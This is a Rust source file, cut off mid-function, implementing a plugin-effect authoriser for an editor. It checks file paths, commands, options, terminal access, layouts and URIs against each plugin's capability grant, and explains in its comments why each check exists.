//! XF.4 — authorising a guest-returned effect's file paths.
//!
//! Design: [`cross-file-writes.md`](../../../docs/dev/architecture/cross-file-writes.md) §6.
//!
//! ## Why the check lives at the boundary
//!
//! `Effect::WriteToFile` writes into a file the editor may not have open. That
//! needs `fs:write` authority over the path, and the check has exactly one
//! place it can run.
//!
//! Not at the applier: by the time an effect reaches `Editor::handle_effect`
//! the host has no idea which plugin produced it, because effects from a
//! plugin and from a native mode are the same type — deliberately, since that
//! is what lets a mode drive an edit without the host growing a per-feature
//! `Action`. Threading a plugin id through the effect would mean putting
//! provenance inside guest-returned data, which is exactly what
//! `provenance_ids_are_host_issued_unique_and_stamp_the_plugin_layer` forbids.
//!
//! At the boundary the provenance is still known: the trampoline holds the
//! plugin's `Store<PluginState>`, and `PluginState::grant` is its effective
//! [`CapabilityGrant`]. So the conversion authorises, and an effect that
//! reaches the editor has already been checked.
//!
//! ## What a denial does
//!
//! Replaces the effect with an `Echo`, so the user is told rather than left
//! wondering why a key did nothing — the same reasoning as
//! `ProviderViewOutcome::Declined`.
//!
//! **And drops what came after it in the batch** (CD.3c). This used to keep
//! the rest of a `Many`, on the reasoning that "one denied write must not
//! silently cancel the other things an action did". That holds for independent
//! effects and is wrong for a commit, where what follows a write presumes it
//! happened: org's capture returned `[write, close the buffer]`, so a denied
//! target closed the capture and the user's text went with it. The host's
//! applier stops a batch after a write that fails for any other reason
//! (`apply_effect_host`); a denial is the same failure, found earlier, and is
//! handled the same way. Effects *before* the write are kept.

use std::path::{Path, PathBuf};

use lattice_core::tracked::TrackedRangeId;
use lattice_grammar::{EchoLevel, Effect as NativeEffect};

/// RF.4d: the space a guest's range id is minted in before the authorizer
/// knows which plugin sent it. No plugin is given it.
pub(crate) const UNASSIGNED_RANGE_SPACE: u32 = 0x7fff_ffff;

/// RF.4d: the editor-wide id of plugin range `guest` in range space `space`
/// (the plugin's numeric id). The top bit marks a plugin's range: native
/// callers mint theirs from [`TrackedRangeId::next`]'s counter, which never
/// reaches it, so a plugin cannot name a snippet's placeholder or the
/// assistant's rewrite region — and, spaces being per plugin, nor another
/// plugin's range.
pub(crate) fn plugin_range_id(space: u32, guest: u32) -> TrackedRangeId {
    TrackedRangeId((1 << 63) | (u64::from(space & 0x7fff_ffff) << 32) | u64::from(guest))
}

/// The guest's own number for `id`, inverting [`plugin_range_id`].
pub(crate) fn guest_range_id(id: TrackedRangeId) -> u32 {
    (id.0 & 0xffff_ffff) as u32
}

use crate::capability::CapabilityGrant;

/// Authorises the file paths in a plugin's returned effects against its grant.
///
/// Built once per plugin at load — a grant never changes for a plugin's life,
/// so nothing here costs anything per keystroke beyond the prefix compare a
/// `WriteToFile` actually needs.
#[derive(Debug, Clone)]
pub struct EffectAuthorizer {
    /// Only the WRITE prefixes. A plugin granted `fs:read` over a tree may not
    /// write into it — `walk_within_grant` accepts read *or* write because a
    /// walk only reads, and this is the other half of that distinction.
    write_prefixes: Vec<PathBuf>,
    /// Every `fs` prefix, read or write: what a posted open may reach. A
    /// plugin may open in the editor only what it could already read.
    fs_prefixes: Vec<PathBuf>,
    /// The plugin's `{project}` grants and the resolver they are read with,
    /// checked per path as the prefixes are.
    project: crate::capability::CapabilityGrant,
    plugin: String,
    /// PMF.6: the option-bound write grants, for naming the option in a refusal.
    option_bound: Vec<crate::capability::OptionBoundGrant>,
    /// RF.4d: the plugin's range space, where its tracked-range ids live.
    /// `UNASSIGNED_RANGE_SPACE` until [`Self::with_range_space`].
    range_space: u32,
    /// OB.3a: what the plugin may name for the host to run.
    gate: CommandGate,
    /// Which forms the plugin may settle.
    forms: FormScope,
    /// Set on a post that finishes a command the user ran: see
    /// [`Self::answering_command`].
    answering_command: bool,
}

/// Which forms a plugin may settle: those in a buffer where one of its own
/// modes is active, the rule `buffer-text` reads by.
///
/// `form-settled` names a buffer, and settling `done` closes a compose form
/// with whatever text it holds or marks a view clean. A plugin naming
/// another's form could throw away text the user typed, so the buffer is
/// checked here, where the plugin is still known. **Default closed:** unset,
/// every settle is refused.
#[derive(Clone, Debug, Default)]
pub struct FormScope {
    plugin: String,
    active_modes: Option<lattice_mode::ActiveModesQueryHandle>,
    owners: Option<crate::ModeOwnersHandle>,
}

impl FormScope {
    /// The scope for `plugin`, reading which modes are active on a buffer
    /// from `active_modes` and whose they are from `owners`.
    pub fn new(
        plugin: impl Into<String>,
        active_modes: Option<lattice_mode::ActiveModesQueryHandle>,
        owners: crate::ModeOwnersHandle,
    ) -> Self {
        Self {
            plugin: plugin.into(),
            active_modes,
            owners: Some(owners),
        }
    }

    /// May the plugin settle the form in `buffer`?
    pub fn permits(&self, buffer: lattice_core::BufferId) -> bool {
        let (Some(active_modes), Some(owners)) = (&self.active_modes, &self.owners) else {
            return false;
        };
        let active = active_modes.active_on(buffer);
        match owners.lock() {
            Ok(owners) => crate::owns_an_active_mode(&owners, &self.plugin, &active),
            Err(_) => {
                tracing::warn!("form-settled: mode-owner table poisoned; refusing");
                false
            }
        }
    }
}

/// OB.3a: which commands, options and programs a plugin may name in what it
/// hands the host.
///
/// Effects lose their provenance once they leave the boundary — that is
/// deliberate (see the module note) — so a command a plugin names runs with
/// the user's whole authority. `shell-command`, `!` and `ex:filter` run a
/// program; `set` moves an option a plugin's grant follows. The plugin's
/// grant cannot be checked where those run, so it is checked here, where the
/// plugin is still known. **Default closed:** a plugin may name its own
/// command, one another plugin exports (D2, `exported_commands`), or a native
/// one its owner opened
/// ([`lattice_grammar::CommandRegistry::allow_plugin_invocation`]), and
/// nothing else — a native command that forgets to say is refused, visibly,
/// rather than reachable by every plugin.
///
/// The name is resolved as the host resolves it before running it
/// ([`lattice_grammar::CommandRegistry::resolve`]: the registered name, else
/// an ex alias such as `terminal`), and never as ex-line syntax: the host
/// dispatches the resolved command and nothing else
/// (`Editor::invoke_command_named`), so the command checked is the command
/// run.
///
/// A native command opened as [`lattice_grammar::PluginAccess::SpawnsWithArgs`]
/// is open bare, but its arguments are a program, so with them it takes
/// `proc:spawn`, as `spawn-terminal` with a command line does.
///
/// The user's `init.rs` (the config authority, PMF.15) is exempt: it is the
/// user's own code.
#[derive(Clone, Default)]
pub struct CommandGate {
    plugin: String,
    commands: Option<lattice_grammar::CommandRegistryHandle>,
    guard: Option<crate::GrantGuardHandle>,
    options: Option<std::sync::Arc<lattice_config::ConfigRegistry>>,
    /// The UNBOUND `proc:spawn`: a terminal running a command is a process.
    proc_spawn: bool,
}

impl std::fmt::Debug for CommandGate {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("CommandGate")
            .field("plugin", &self.plugin)
            .field("commands", &self.commands.is_some())
            .field("guard", &self.guard.is_some())
            .field("options", &self.options.is_some())
            .field("proc_spawn", &self.proc_spawn)
            .finish()
    }
}

impl CommandGate {
    /// The gate for `plugin`, checking against the editor's `commands` and the
    /// shared grant guard; `options` resolves an option alias to the name the
    /// guard knows.
    pub(crate) fn new(
        plugin: impl Into<String>,
        grant: &CapabilityGrant,
        commands: Option<lattice_grammar::CommandRegistryHandle>,
        guard: crate::GrantGuardHandle,
        options: Option<std::sync::Arc<lattice_config::ConfigRegistry>>,
    ) -> Self {
        Self {
            plugin: plugin.into(),
            commands,
            guard: Some(guard),
            options,
            proc_spawn: grant.proc_spawn,
        }
    }

    /// A test's gate for `plugin`, which owns grammar instance `instance`:
    /// what the host records when it instantiates that plugin's grammar seam.
    #[cfg(test)]
    pub(crate) fn owning(plugin: &str, instance: u32) -> Self {
        let mut guard = crate::GrantGuard::default();
        let manifest =
            crate::PluginManifest::new(plugin, Vec::new(), lattice_mode::CapabilitySet::empty());
        guard.record_commands(instance, &manifest);
        Self {
            plugin: plugin.to_string(),
            guard: Some(std::sync::Arc::new(std::sync::RwLock::new(guard))),
            ..Self::default()
        }
    }

    /// Is this the user's `init.rs`?
    pub(crate) fn is_authority(&self) -> bool {
        self.guard.as_ref().is_some_and(|guard| {
            guard
                .read()
                .unwrap_or_else(std::sync::PoisonError::into_inner)
                .authority
                .as_deref()
                == Some(self.plugin.as_str())
        })
    }

    /// May the plugin name command `name`, with arguments it does not
    /// control or does not say (a prompt's answer, a picker row's)? `Err` is
    /// the refusal, for the user.
    pub fn check_command(&self, name: &str) -> Result<(), String> {
        self.check_invocation(name, false)
    }

    /// May the plugin name command `name`, `bare` when it passes no
    /// arguments at all? `Err` is the refusal, for the user.
    pub fn check_invocation(&self, name: &str, bare: bool) -> Result<(), String> {
        if self.is_authority() {
            return Ok(());
        }
        let permitted = self.commands.as_ref().and_then(|commands| {
            let commands = commands.load();
            let id = commands.resolve(name)?;
            commands
                .lookup(id)
                .map(|spec| (self.permits_with(spec, bare), spec.plugin_access))
        });
        match permitted {
            Some((true, _)) => Ok(()),
            Some((false, lattice_grammar::PluginAccess::SpawnsWithArgs)) => Err(format!(
                "{}: refused to run `{name}` with arguments — they are a program to run, \
                 which needs the `proc:spawn` capability",
                self.plugin
            )),
            Some((false, _)) => Err(self.refusal(name)),
            None => Err(format!(
                "{}: refused to run `{name}` — no command is registered under that name",
                self.plugin
            )),
        }
    }

    /// May the plugin run the command `spec` describes? For a caller that has
    /// already resolved the name against its own registry snapshot — and runs
    /// what it resolved — so the check and the run see the same command.
    ///
    /// D2: a plugin command only when it is the caller's own (its manifest
    /// id owns the grammar instance that registered it) or its owner lists it
    /// in `exported_commands`. Any plugin's command used to pass, so one
    /// plugin could run another's (org's babel runner, a picker's delete
    /// verb) with the user's whole authority.
    ///
    /// The arguments are taken as unknown, so a command whose arguments are a
    /// program needs `proc:spawn` here; see [`Self::check_invocation`].
    pub fn permits(&self, spec: &lattice_grammar::CommandSpec) -> bool {
        self.permits_with(spec, false)
    }

    fn permits_with(&self, spec: &lattice_grammar::CommandSpec, bare: bool) -> bool {
        use lattice_grammar::PluginAccess;
        if self.is_authority() {
            return true;
        }
        match spec.plugin_access {
            PluginAccess::Open => return true,
            PluginAccess::SpawnsWithArgs => return bare || self.proc_spawn,
            PluginAccess::Closed => {}
        }
        let lattice_grammar::source::SourceLayer::Plugin(instance) = spec.source.layer else {
            return false;
        };
        self.guard.as_ref().is_some_and(|guard| {
            guard
                .read()
                .unwrap_or_else(std::sync::PoisonError::into_inner)
                .may_invoke(instance, &self.plugin, &spec.name)
        })
    }

    /// The refusal for a command the plugin may not run.
    pub fn refusal(&self, name: &str) -> String {
        format!(
            "{}: refused to run `{name}` — a plugin may run only its own commands, those \
             another plugin exports, and the editor commands opened to plugins",
            self.plugin
        )
    }

    /// Does `name` name a REGISTERED command the plugin may not run? `false`
    /// for one not registered (yet) — see the picker's delete verb, the one
    /// caller that checks before the plugin's own commands exist.
    pub(crate) fn names_a_closed_command(&self, name: &str) -> bool {
        if self.is_authority() {
            return false;
        }
        let Some(commands) = &self.commands else {
            return false;
        };
        let commands = commands.load();
        commands
            .resolve(name)
            .and_then(|id| commands.lookup(id))
            .is_some_and(|spec| !self.permits(spec))
    }

    /// May the plugin apply `:set {spec}`? Refused when it names an option a
    /// plugin's grant follows (PMF.5) — the config seam's `set-option` refuses
    /// the same, and an effect must not be the way round it.
    pub fn check_set_option(&self, spec: &str) -> Result<(), String> {
        if self.is_authority() {
            return Ok(());
        }
        let Some(guard) = &self.guard else {
            return Ok(());
        };
        let Ok(parsed) = lattice_config::parse_set(spec) else {
            // The host's parse fails the same way and writes nothing.
            return Ok(());
        };
        let name = match parsed {
            lattice_config::ParsedSet::Query(_) => return Ok(()),
            lattice_config::ParsedSet::Assign { name, .. }
            | lattice_config::ParsedSet::NameOnly(name)
            | lattice_config::ParsedSet::Reset(name) => vec![name],
            // `noX` may name `noX` itself or negate `X`: check both.
            lattice_config::ParsedSet::Negate(rest) => vec![format!("no{rest}"), rest],
        };
        let guard = guard
            .read()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        for written in name {
            // The guard knows canonical names; an alias the plugin itself
            // registered must not be the way past it.
            let canonical = self
                .options
                .as_ref()
                .and_then(|o| o.lookup(&written))
                .map(|o| o.name().to_string());
            for option in std::iter::once(written.as_str()).chain(canonical.as_deref()) {
                if guard.refuses(option, Some(&self.plugin)) {
                    return Err(format!(
                        "{}: refused to set `{option}` — it decides what a plugin may access \
                         or run, so only your configuration (`:set`, lattice.toml, init.rs) \
                         can change it",
                        self.plugin
                    ));
                }
            }
        }
        Ok(())
    }

    /// May the plugin open a terminal running `cmd_line`, with `env` added?
    /// A terminal that runs a command is a process, so it takes the unbound
    /// `proc:spawn`. Without a command it is the user's own shell, in front of
    /// them (`:project-shell`), and that needs nothing, but only as the user
    /// would get it: with no environment of the plugin's. A variable is code
    /// in the shell it reaches (`BASH_ENV`, `PROMPT_COMMAND`, `LD_PRELOAD`),
    /// so `env` takes `proc:spawn` too (review, 2026-11-23).
    pub fn check_terminal(
        &self,
        cmd_line: Option<&str>,
        env: &[(String, String)],
    ) -> Result<(), String> {
        if self.proc_spawn || self.is_authority() {
            return Ok(());
        }
        match (cmd_line, env.first()) {
            (Some(cmd), _) => Err(format!(
                "{}: refused to run `{cmd}` in a terminal — that needs the `proc:spawn` capability",
                self.plugin
            )),
            (None, Some((name, _))) => Err(format!(
                "{}: refused to open a shell with `{name}` set — setting a shell's environment \
                 needs the `proc:spawn` capability",
                self.plugin
            )),
            (None, None) => Ok(()),
        }
    }

    /// May the plugin type into the focused terminal? Bytes into a shell are a
    /// command it runs, in whatever terminal the user has in front of them, so
    /// this takes `proc:spawn` as running one does (review, 2026-11-23).
    pub fn check_terminal_input(&self) -> Result<(), String> {
        if self.proc_spawn || self.is_authority() {
            return Ok(());
        }
        Err(format!(
            "{}: refused to type into a terminal — that needs the `proc:spawn` capability",
            self.plugin
        ))
    }
}

impl EffectAuthorizer {
    pub fn new(grant: &CapabilityGrant, plugin: impl Into<String>) -> Self {
        Self {
            write_prefixes: grant
                .fs
                .iter()
                .filter(|g| g.write)
                .map(|g| g.prefix.clone())
                .collect(),
            fs_prefixes: grant.fs.iter().map(|g| g.prefix.clone()).collect(),
            project: crate::capability::CapabilityGrant {
                project_fs: grant.project_fs.clone(),
                projects: grant.projects.clone(),
                ..crate::capability::CapabilityGrant::default()
            },
            plugin: plugin.into(),
            option_bound: Vec::new(),
            range_space: UNASSIGNED_RANGE_SPACE,
            gate: CommandGate {
                plugin: String::new(),
                proc_spawn: grant.proc_spawn,
                ..CommandGate::default()
            },
            forms: FormScope::default(),
            answering_command: false,
        }
    }

    /// OB.3a: check the commands, options and programs this plugin names
    /// against `gate`. Unset, the gate refuses every command (no registry to
    /// find one in) and every terminal command a plugin without `proc:spawn`
    /// asks for.
    pub fn with_command_gate(mut self, gate: CommandGate) -> Self {
        self.gate = gate;
        self
    }

    /// Which forms this plugin may settle. Unset, it may settle none.
    pub fn with_form_scope(mut self, forms: FormScope) -> Self {
        self.forms = forms;
        self
    }

    /// Whether these effects finish a command the user ran, handed by the
    /// plugin to its own event handler (`Event::Deferred { asked }`). Such a
    /// post may lay out the current tab, as the command could have, provided
    /// it names the tab as it was read (`if-unchanged`): it lands moments
    /// after the command, and a tab the user changed meanwhile is refused
    /// rather than rearranged. Nothing else it posts is held any less.
    pub fn answering_command(mut self, answering: bool) -> Self {
        self.answering_command = answering;
        self
    }

    /// OB.3a: the gate, for the seams that hand the host a command name
    /// outside an effect (a picker's accept, a row's routing).
    pub fn command_gate(&self) -> &CommandGate {
        &self.gate
    }

    /// RF.4d: move this plugin's tracked-range ids into `space`, its numeric
    /// plugin id — the same space `document.tracked-range` reads from.
    pub fn with_range_space(mut self, space: u32) -> Self {
        self.range_space = space;
        self
    }

    /// PMF.6: the option-bound write grants behind `write_prefixes`, so a
    /// refusal names the option that decides where the plugin may write —
    /// *outside org.directory (~/notes) — set org.directory …* — instead of a
    /// generic "outside the granted paths" the user cannot act on.
    pub fn with_option_bound(mut self, bound: Vec<crate::capability::OptionBoundGrant>) -> Self {
        self.option_bound = bound.into_iter().filter(|g| g.write).collect();
        self
    }

    /// The refusal text for a write to `path` outside every grant.
    fn refusal(&self, path: &Path) -> String {
        self.refusal_to("write", path)
    }

    /// The refusal text for doing `verb` to `path` outside every grant,
    /// naming the option that decides where when the grant follows one.
    fn refusal_to(&self, verb: &str, path: &Path) -> String {
        if self.option_bound.is_empty() {
            return format!(
                "{}: {verb} denied — {} is outside the plugin's granted paths",
                self.plugin,
                path.display()
            );
        }
        let shown = |p: &Option<std::path::PathBuf>| match p {
            Some(p) => lattice_core::home::contract_tilde(p),
            None => "not set".to_string(),
        };
        let where_ = self
            .option_bound
            .iter()
            .map(|g| format!("{} ({})", g.option, shown(&g.path)))
            .collect::<Vec<_>>()
            .join(", ");
        format!(
            "{}: {verb} denied — {} is outside {} — set {} to change where {} may {verb}",
            self.plugin,
            lattice_core::home::contract_tilde(path),
            where_,
            self.option_bound[0].option,
            self.plugin
        )
    }

    /// True when `path` lies within one of the plugin's `fs` prefixes, read or
    /// write: [`Self::permits_write`]'s comparison over the wider set.
    fn permits_open(&self, path: &Path) -> bool {
        let real = resolve_for_compare(path);
        if self.project.project_link_escapes(path, &real, false) {
            return false;
        }
        self.fs_prefixes.iter().any(|prefix| {
            let canon_prefix = std::fs::canonicalize(prefix).unwrap_or_else(|_| prefix.clone());
            real.starts_with(&canon_prefix)
        }) || self.project.project_permits(&real, false)
    }

    /// A posted open of `path`: the host-applied open when the plugin may
    /// read there, otherwise the refusal.
    ///
    /// Only an absolute path: the host resolves a relative one against the
    /// editor's working directory, which is not what the grant was compared
    /// against. `force` (discard unsaved changes on reload) is never posted:
    /// a background result must not throw away the user's edits.
    ///
    /// The open becomes [`NativeEffect::OpenBufferAtColumn`] with no column
    /// because a post drains host-side (`run_tick_pending` →
    /// `handle_effect`), where the peer-applied `OpenBuffer` is dropped.
    fn posted_open(&self, path: Option<PathBuf>, force: bool) -> Result<NativeEffect, String> {
        let Some(path) = path else {
            return Err(format!(
                "{}: refused OpenBuffer without a path — a post has no buffer to reload",
                self.plugin
            ));
        };
        if force {
            return Err(format!(
                "{}: refused a forced open of {} — a post may not discard unsaved changes",
                self.plugin,
                path.display()
            ));
        }
        Ok(NativeEffect::OpenBufferAtColumn {
            path: Some(self.posted_path(path)?),
            column: None,
            force: false,
        })
    }

    /// A path a post may open or show: absolute, since the host resolves a
    /// relative one against the editor's working directory, which is not
    /// what the grant was compared against; and inside the plugin's `fs`
    /// grants, so it shows only what the plugin could already have written.
    pub(crate) fn posted_path(&self, path: PathBuf) -> Result<PathBuf, String> {
        if !path.is_absolute() {
            return Err(format!(
                "{}: refused to open {} — a posted open needs an absolute path",
                self.plugin,
                path.display()
            ));
        }
        if !self.permits_open(&path) {
            return Err(self.refusal_to("open", &path));
        }
        Ok(path)
    }

    /// A posted `display-buffer`: a file is held to [`Self::posted_path`]; a
    /// synthetic buffer is the plugin's own, as a posted
    /// `open-synthetic-buffer` is.
    fn posted_display(
        &self,
        content: lattice_core::ui::display::DisplayContent,
        source: lattice_core::ui::display::DisplaySource,
        placement: lattice_core::ui::display::Placement,
    ) -> Result<NativeEffect, String> {
        use lattice_core::ui::display::DisplayContent;
        let content = match content {
            DisplayContent::File(path) => DisplayContent::File(self.posted_path(path)?),
            synthetic @ DisplayContent::Synthetic(_) => synthetic,
        };
        Ok(NativeEffect::DisplayBuffer {
            content: Box::new(content),
            source,
            placement,
        })
    }

    /// A rule set as this plugin's own: published under its id, whatever the
    /// guest sent, so it can neither replace another publisher's set nor
    /// outlive its own unload; and `init.rs`'s set in the `init.rs` tier.
    fn own_rules(
        &self,
        tier: lattice_core::ui::display::RuleTier,
        rules: Vec<lattice_core::ui::display::PlacementRule>,
    ) -> NativeEffect {
        let tier = if self.gate.is_authority() {
            lattice_core::ui::display::RuleTier::Init
        } else {
            tier
        };
        NativeEffect::SetPlacementRules {
            publisher: self.plugin.clone(),
            tier,
            rules,
        }
    }

    /// The gate's verdict on every command pane of a layout: each runs the
    /// command its name names (`command_parts`), so each is checked as an
    /// `invoke-command` of that name is.
    fn check_layout_commands(
        &self,
        spec: &lattice_core::ui::layout::LayoutSpec,
    ) -> Result<(), String> {
        fn walk(
            node: &lattice_core::ui::layout::NodeSpec,
            check: &mut dyn FnMut(&str) -> Result<(), String>,
        ) -> Result<(), String> {
            use lattice_core::ui::layout::{NodeSpec, PaneContent};
            match node {
                NodeSpec::Split { children, .. } => children
                    .iter()
                    .try_for_each(|child| walk(&child.node, check)),
                NodeSpec::Pane(pane) => match &pane.content {
                    PaneContent::Command(line) => check(line),
                    _ => Ok(()),
                },
            }
        }
        let mut check = |line: &str| {
            let (name, args) = lattice_core::ui::layout::command_parts(line);
            self.gate.check_invocation(name, args.is_empty())
        };
        spec.tabs
            .iter()
            .try_for_each(|tab| walk(&tab.root, &mut check))
    }

    /// A posted `apply-layout`: it must open a new tab, since a layout that
    /// arrives with nothing asked for may not rearrange the panes the user is
    /// working in (one answering the user's command may, under
    /// `if-unchanged`; see [`Self::answering_command`]); each file pane is held to [`Self::posted_path`]; and a
    /// command pane is refused, since a plugin may not run a command from the
    /// background.
    fn posted_layout(
        &self,
        mut spec: lattice_core::ui::layout::LayoutSpec,
        target: lattice_core::ui::layout::ApplyTarget,
        if_unchanged: Option<lattice_core::ui::layout::TabVersion>,
    ) -> Result<NativeEffect, String> {
        if target == lattice_core::ui::layout::ApplyTarget::CurrentTab
            && !(self.answering_command && if_unchanged.is_some())
        {
            return Err(format!(
                "{}: refused a layout for the current tab — from the background, a \
                 plugin's layout opens a new tab",
                self.plugin
            ));
        }
        for tab in &mut spec.tabs {
            self.posted_layout_node(&mut tab.root)?;
        }
        Ok(NativeEffect::ApplyLayout {
            spec: Box::new(spec),
            target,
            if_unchanged,
        })
    }

    fn posted_layout_node(
        &self,
        node: &mut lattice_core::ui::layout::NodeSpec,
    ) -> Result<(), String> {
        use lattice_core::ui::layout::{NodeSpec, PaneContent};
        match node {
            NodeSpec::Split { children, .. } => {
                for child in children {
                    self.posted_layout_node(&mut child.node)?;
                }
                Ok(())
            }
            NodeSpec::Pane(pane) => match &mut pane.content {
                PaneContent::File(path) => {
                    *path = self.posted_path(std::mem::take(path))?;
                    Ok(())
                }
                PaneContent::Command(line) => Err(format!(
                    "{}: refused a layout pane running `{line}` — a plugin may not run a \
                     command from the background",
                    self.plugin
                )),
                // A synthetic buffer is the plugin's own, as in a posted
                // `display-buffer`.
                PaneContent::Existing(_)
                | PaneContent::Buffer(_)
                | PaneContent::Synthetic(_)
                | PaneContent::Empty => Ok(()),
            },
        }
    }

    /// A posted `open-external-uri`: kept when it names a file the plugin may
    /// read, as an absolute path or a `file://` URI.
    ///
    /// Anything else (`https:`, `mailto:`) is refused: a background job has
    /// no business sending the user to a web page. A `file://` URI with a
    /// percent-escape is refused rather than decoded, because the check would
    /// see `%2e%2e` while the OS handler opens `..`.
    fn posted_external(&self, uri: String) -> Result<NativeEffect, String> {
        let path = match uri.strip_prefix("file://") {
            // Only `file:///abs`: a host part (`file://localhost/abs`)
            // would be checked as a relative path while the opener reads
            // the absolute one.
            Some(rest) if !rest.contains('%') && rest.starts_with('/') => file_uri_path(rest),
            Some(_) => {
                return Err(format!(
                    "{}: refused to open {uri} — post the absolute path, not a URI with a host or escapes",
                    self.plugin
                ));
            }
            None if Path::new(&uri).is_absolute() => PathBuf::from(&uri),
            None => {
                return Err(format!(
                    "{}: refused to open {uri} — a plugin may post only a file it can read",
                    self.plugin
                ));
            }
        };
        if !self.permits_open(&path) {
            return Err(self.refusal_to("open", &path));
        }
        Ok(NativeEffect::OpenExternalUri { uri })
    }

    /// True when `path` lies within one of the plugin's `fs:write` prefixes.
    ///
    /// Both sides are canonicalized so a `..` segment cannot escape a granted
    /// prefix — the same rule `host_services::grant_permits_walk` applies, and
    /// for the same reason.
    ///
    /// **A target that does not exist yet canonicalizes its nearest real
    /// ANCESTOR.** Capture's first run creates its file, and a non-existent
    /// path canonicalizes to nothing; without this, "create the capture file"
    /// would be a permanent denial and the feature would be unreachable by
    /// design. Walking up rather than stopping at the immediate parent is what
    /// makes the same true when the directory is new too — see
    /// [`resolve_for_compare`].
    ///
    /// A path that still will not resolve falls back to its raw form, which
    /// requires a literal prefix match — so it can only ever deny more, never
    /// widen. Failing safe.
    pub fn permits_write(&self, path: &Path) -> bool {
        if self.write_prefixes.is_empty() && self.project.project_fs.is_empty() {
            return false;
        }
        // A dangling link resolves to nowhere, so the path would be checked
        // as if it were the link's own name, inside the grant; the write
        // then follows it and creates its target wherever it points.
        if has_dangling_link(path) {
            return false;
        }
        let real = resolve_for_compare(path);
        if self.project.project_link_escapes(path, &real, true) {
            return false;
        }
        self.write_prefixes.iter().any(|prefix| {
            let canon_prefix = std::fs::canonicalize(prefix).unwrap_or_else(|_| prefix.clone());
            real.starts_with(&canon_prefix)
        }) || self.project.project_permits(&real, true)
    }

    /// Authorise an effect, replacing any unpermitted `WriteToFile` with an
    /// `Echo` naming the refusal.
    ///
    /// Recurses into `Many` so a write buried in a compound effect is checked
    /// too — an unchecked path there would be the whole gate, bypassed by
    /// wrapping.
    pub fn authorize(&self, effect: NativeEffect) -> NativeEffect {
        self.authorize_batch(effect).0
    }

    /// [`Self::authorize`], also reporting whether a write was denied — the
    /// signal that truncates every enclosing `Many`, not only the innermost.
    fn authorize_batch(&self, effect: NativeEffect) -> (NativeEffect, bool) {
        match effect {
            NativeEffect::Many(parts) => {
                let mut kept = Vec::with_capacity(parts.len());
                for part in parts {
                    let (part, denied) = self.authorize_batch(part);
                    kept.push(part);
                    if denied {
                        return (NativeEffect::Many(kept), true);
                    }
                }
                (NativeEffect::Many(kept), false)
            }
            NativeEffect::WriteToFile { ref path, .. } if !self.permits_write(path) => {
                // `info!`: one-shot and user-actionable ("a plugin was denied
                // fs access"), which is the level rule's own example — not the
                // per-keystroke `debug!` class.
                tracing::info!(
                    plugin = %self.plugin,
                    path = %path.display(),
                    "write-to-file denied: outside the plugin's fs:write grant"
                );
                (
                    NativeEffect::Echo {
                        level: EchoLevel::Warn,
                        text: self.refusal(path),
                    },
                    true,
                )
            }
            // OB.3a: what names a command, an option or a program.
            effect @ (NativeEffect::InvokeCommand { .. }
            | NativeEffect::Confirm { .. }
            | NativeEffect::OpenPrompt { .. }
            | NativeEffect::OpenPicker {
                fill_action: Some(_),
                ..
            }
            | NativeEffect::Lsp(lattice_grammar::LspRequest::CodeActions {
                otherwise: Some(_),
                ..
            })
            | NativeEffect::SetOption { .. }
            | NativeEffect::SetLocalOption { .. }
            | NativeEffect::SetGlobalOption { .. }
            | NativeEffect::SpawnTerminal { .. }
            | NativeEffect::TerminalInput(_)) => match self.check_named(&effect) {
                Ok(()) => (effect, false),
                Err(text) => {
                    // `info!`: one-shot and user-actionable, as a denied write is.
                    tracing::info!(plugin = %self.plugin, %text, "plugin effect refused");
                    (
                        NativeEffect::Echo {
                            level: EchoLevel::Warn,
                            text,
                        },
                        true,
                    )
                }
            },
            NativeEffect::ApplyLayout {
                spec,
                target,
                if_unchanged,
            } => match self.check_layout_commands(&spec) {
                Ok(()) => (
                    NativeEffect::ApplyLayout {
                        spec,
                        target,
                        if_unchanged,
                    },
                    false,
                ),
                Err(text) => {
                    tracing::info!(plugin = %self.plugin, %text, "plugin layout refused");
                    (
                        NativeEffect::Echo {
                            level: EchoLevel::Warn,
                            text,
                        },
                        true,
                    )
                }
            },
            NativeEffect::SetPlacementRules { tier, rules, .. } => {
                (self.own_rules(tier, rules), false)
            }
            NativeEffect::FormSettled { buffer, .. } if !self.forms.permits(buffer) => {
                tracing::info!(
                    plugin = %self.plugin,
                    buffer = buffer.0,
                    "form-settled refused: none of this plugin's modes is active there"
                );
                (
                    NativeEffect::Echo {
                        level: EchoLevel::Warn,
                        text: format!(
                            "{}: may not settle buffer #{}, which none of its modes runs in",
                            self.plugin, buffer.0
                        ),
                    },
                    true,
                )
            }
            // RF.4d: the id came across in the unassigned space; this is the
            // one place that knows whose it is.
            NativeEffect::TrackRange {
                target,
                id,
                range,
                element,
            } => (
                NativeEffect::TrackRange {
                    target,
                    id: plugin_range_id(self.range_space, guest_range_id(id)),
                    range,
                    element,
                },
                false,
            ),
            NativeEffect::UntrackRange { target, id } => (
                NativeEffect::UntrackRange {
                    target,
                    id: plugin_range_id(self.range_space, guest_range_id(id)),
                },
                false,
            ),
            other => (other, false),
        }
    }
}

/// Does `args` pass nothing at all? `Args::None`, or an empty string or
/// list. Strict: a string of spaces is passed on as one, so it is arguments.
fn args_are_empty(args: &lattice_grammar::Args) -> bool {
    match args {
        lattice_grammar::Args::None => true,
        lattice_grammar::Args::String(s) => s.is_empty(),
        lattice_grammar::Args::List(items) => items.is_empty(),
        lattice_grammar::Args::Char(_) | lattice_grammar::Args::Bytes(_) => false,
    }
}

impl EffectAuthorizer {
    /// OB.3a: the gate's verdict on an effect that names a command, an option
    /// or a program.
    fn check_named(&self, effect: &NativeEffect) -> Result<(), String> {
        let gate = &self.gate;
        match effect {
            NativeEffect::InvokeCommand { id, args } => {
                gate.check_invocation(id, args_are_empty(args))
            }
            // Both answers run a command with the confirm's arguments, so
            // both are checked: `n` declining must not be the way in.
            NativeEffect::Confirm {
                yes_action,
                no_action,
                args,
                ..
            } => {
                let bare = args_are_empty(args);
                gate.check_invocation(yes_action, bare)?;
                no_action
                    .as_deref()
                    .map_or(Ok(()), |no| gate.check_invocation(no, bare))
            }
            NativeEffect::OpenPrompt {
                on_submit_action, ..
            } => gate.check_command(on_submit_action),
            NativeEffect::OpenPicker {
                fill_action: Some(action),
                ..
            } => gate.check_command(action),
            NativeEffect::Lsp(lattice_grammar::LspRequest::CodeActions {
                otherwise: Some(fallback),
                ..
            }) => gate.check_invocation(&fallback.id, args_are_empty(&fallback.args)),
            NativeEffect::SetOption { spec }
